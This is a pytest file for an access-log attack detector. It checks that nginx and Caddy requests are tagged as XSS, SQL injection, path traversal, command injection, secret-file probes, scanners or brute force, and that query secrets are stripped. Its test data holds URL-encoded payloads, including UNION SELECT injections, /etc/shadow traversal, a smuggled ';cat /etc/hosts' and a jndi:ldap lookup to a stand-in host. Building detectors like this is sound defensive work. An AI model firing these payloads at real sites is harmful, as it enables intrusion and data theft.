"""Attacks found in every request of the access log, whatever the site answered: injections, path traversal, secret files, scanners,
password guessing and word-list scans. Only the path and the part of the query that matched leave the server."""

import json
from datetime import datetime, timedelta, timezone

import pytest

from collector.logs import (
    BRUTE_FORCE_PER_CYCLE,
    MAX_4XX_PER_CYCLE,
    SCAN_MISSING_PATHS,
    LogLine,
    LogReader,
    attack_line,
    find_attack,
    select,
)

NOW = datetime(2026, 1, 1, 12, 0, 0, tzinfo=timezone.utc)


def nginx(target, status=200, method="GET", agent="Mozilla/5.0 (X11)"):
    return f'172.18.0.2 - - [01/Jan/2026:12:00:00 +0000] "{method} {target} HTTP/1.1" {status} 120 "-" "{agent}"'


def caddy(uri, status=200, agent="Mozilla/5.0"):
    return json.dumps({"level": "info", "ts": NOW.timestamp(), "msg": "handled request", "status": status,
                       "request": {"remote_ip": "203.0.113.7", "method": "GET", "uri": uri, "headers": {"User-Agent": [agent]}}})


@pytest.mark.parametrize("target,kind", [
    ("/search?q=%3Cscript%3Ealert%281%29%3C/script%3E", "xss"),
    ("/search?q=javascript%3Aalert%281%29", "xss"),
    ("/search?q=%22%3E%3Csvg/onload%3Dalert%281%29%3E", "xss"),
    ("/search?q=%253Cscript%253E", "xss"),  # encoded twice
    ("/api/products/%27%20UNION%20SELECT%20username%2Cpassword%20FROM%20users--", "sql_injection"),
    ("/api/products/1%27%20AND%20SLEEP%285%29--", "sql_injection"),
    ("/item?id=1%27%20OR%20%271%27%3D%271", "sql_injection"),
    ("/login?user=admin%27--", "sql_injection"),
    ("/download?file=../../../../etc/passwd", "path_traversal"),
    ("/static/..%2F..%2F..%2Fetc%2Fshadow", "path_traversal"),
    ("/ping?host=127.0.0.1%3Bcat%20/etc/hosts", "command_injection"),
    ("/x?u=%24%7Bjndi%3Aldap%3A//evil/a%7D", "command_injection"),
    ("/.env", "sensitive_file"),
    ("/wp-login.php", "sensitive_file"),
    ("/backup.sql", "sensitive_file"),
])
def test_attacks_are_found_even_when_the_site_answered_200(target, kind):
    line = attack_line(nginx(target), "nginx")
    assert line is not None and f"[attack: {kind}]" in line.message and line.http_status == 200


@pytest.mark.parametrize("target", [
    "/search?q=red+shoes", "/search?q=rock+%27n%27+roll", "/blog/select-the-best-from-our-shop", "/about", "/api/orders?page=2&sort=date",
    "/search?q=O%27Brien", "/.well-known/acme-challenge/abc", "/docs/env-variables", "/github", "/config.json",
])
def test_ordinary_requests_are_not_attacks(target):
    assert attack_line(nginx(target), "nginx") is None


def test_only_the_matching_part_of_the_query_is_sent():
    line = attack_line(nginx("/search?token=sekret123abc&q=%3Cscript%3Ealert(1)%3C/script%3E&page=2"), "nginx")
    assert line.path == "/search" and "q=<script>alert(1)</script>" in line.message
    blob = json.dumps(line.__dict__)
    for hidden in ("sekret123abc", "token", "page=2", "172.18.0.2", "Mozilla"):
        assert hidden not in blob


def test_a_scanner_is_known_by_its_user_agent_and_only_its_name_is_kept():
    line = attack_line(nginx("/", agent="sqlmap/1.7.2#stable (https://sqlmap.org)"), "nginx")
    assert "[attack: scanner]" in line.message and "(tool: sqlmap)" in line.message and "https" not in line.message
    assert find_attack("/", "Mozilla/5.0 (Windows NT 10.0)") is None


def test_caddy_lines_are_checked_too():
    line = attack_line(caddy("/search?q=<script>x</script>"), "caddy")
    assert line.source == "caddy" and "[attack: xss]" in line.message
    assert "[attack: scanner]" in attack_line(caddy("/", agent="Nuclei - Open-source project"), "caddy").message
    assert attack_line(caddy("/search?q=shoes"), "caddy") is None


def test_attacks_are_kept_ahead_of_ordinary_4xx_and_not_capped():
    misses = [LogLine(occurred_at=NOW.isoformat(), source="nginx", message=f"GET /m{i} returned 404", level="warning", http_status=404, path=f"/m{i}") for i in range(40)]
    attacks = [LogLine(occurred_at=NOW.isoformat(), source="nginx", message=f"GET /p{i} returned 404 [attack: path_traversal]", level="warning", http_status=404, path=f"/p{i}") for i in range(15)]
    kept = select(misses + attacks)
    assert sum("[attack:" in l.message for l in kept) == 15
    assert sum("[attack:" not in l.message for l in kept) == MAX_4XX_PER_CYCLE


def reader_with(tmp_path, lines):
    log = tmp_path / "access.log"
    log.write_text("", encoding="utf-8")
    reader = LogReader(nginx_access=str(log), clock=iter([NOW, NOW + timedelta(seconds=30)]).__next__)
    assert reader.read() == []
    with open(log, "a", encoding="utf-8") as f:
        f.write("\n".join(lines) + "\n")
    return reader.read(), reader


def test_password_guessing_is_one_summary_line(tmp_path):
    out, _ = reader_with(tmp_path, [nginx("/login", status=401, method="POST") for _ in range(BRUTE_FORCE_PER_CYCLE)])
    brute = [l for l in out if "[attack: brute_force]" in l["message"]]
    assert len(brute) == 1 and f"{BRUTE_FORCE_PER_CYCLE} sign-in attempts" in brute[0]["message"] and brute[0]["path"] == "/login"


def test_a_few_sign_ins_are_not_brute_force(tmp_path):
    out, _ = reader_with(tmp_path, [nginx("/login", status=401, method="POST") for _ in range(BRUTE_FORCE_PER_CYCLE - 1)])
    assert not any("brute_force" in l["message"] for l in out)


def test_a_word_list_scan_is_one_summary_line(tmp_path):
    out, _ = reader_with(tmp_path, [nginx(f"/old-page-{i}", status=404) for i in range(SCAN_MISSING_PATHS)])
    assert sum("[attack: scanner]" in l["message"] and "different missing pages" in l["message"] for l in out) == 1


class WebContainer:
    """An nginx container that logs to its output, next to an access log file that nothing writes to."""

    def __init__(self, text=""):
        self.text = text

    def list_monitored(self):
        return ["production-nginx-1"]

    def logs(self, name, since, tail):
        return self.text

    def inspect(self, name):
        return type("Info", (), {"image": "nginx:1.27"})()


def stamped(lines):
    return "".join(f"2026-01-01T12:00:{i % 60:02d}Z {line}\n" for i, line in enumerate(lines))


def container_reader(log_file=None):
    runtime = WebContainer()
    reader = LogReader(nginx_access=str(log_file) if log_file else "", containers=runtime, clock=iter([NOW, NOW + timedelta(seconds=30)]).__next__)
    reader.read()
    return reader, runtime


def test_traffic_is_counted_from_the_web_container_when_the_access_log_file_only_has_a_trickle(tmp_path):
    log = tmp_path / "access.log"
    log.write_text("", encoding="utf-8")
    reader, runtime = container_reader(log)
    log.write_text(nginx("/") + "\n" + nginx("/") + "\n", encoding="utf-8")  # a health check on the host
    runtime.text = stamped(nginx(f"/page/{i % 7}") for i in range(40))
    lines = reader.read()
    assert reader.traffic is not None and reader.traffic["requests"] == 40
    assert lines == []  # ordinary visits are counted, not sent


def test_an_attack_in_the_web_container_output_is_sent():
    reader, runtime = container_reader()
    runtime.text = stamped([nginx("/search?q=%3Cscript%3Ealert(1)%3C/script%3E")])
    lines = reader.read()
    assert len(lines) == 1 and "[attack: xss]" in lines[0]["message"] and lines[0]["container_name"] == "production-nginx-1"


def test_password_guessing_by_a_tool_is_both_a_scanner_and_brute_force():
    """The demo's brute force: many POSTs to /login answered 401, sent by tools that name themselves (sqlmap, nikto)."""
    reader, runtime = container_reader()
    runtime.text = stamped(nginx("/demo-site/login", status=401, method="POST", agent="sqlmap/1.7") for _ in range(BRUTE_FORCE_PER_CYCLE + 10))
    messages = [l["message"] for l in reader.read()]
    assert any("[attack: scanner]" in m and "(tool: sqlmap)" in m for m in messages)
    assert any("[attack: brute_force]" in m and "/demo-site/login" in m for m in messages)
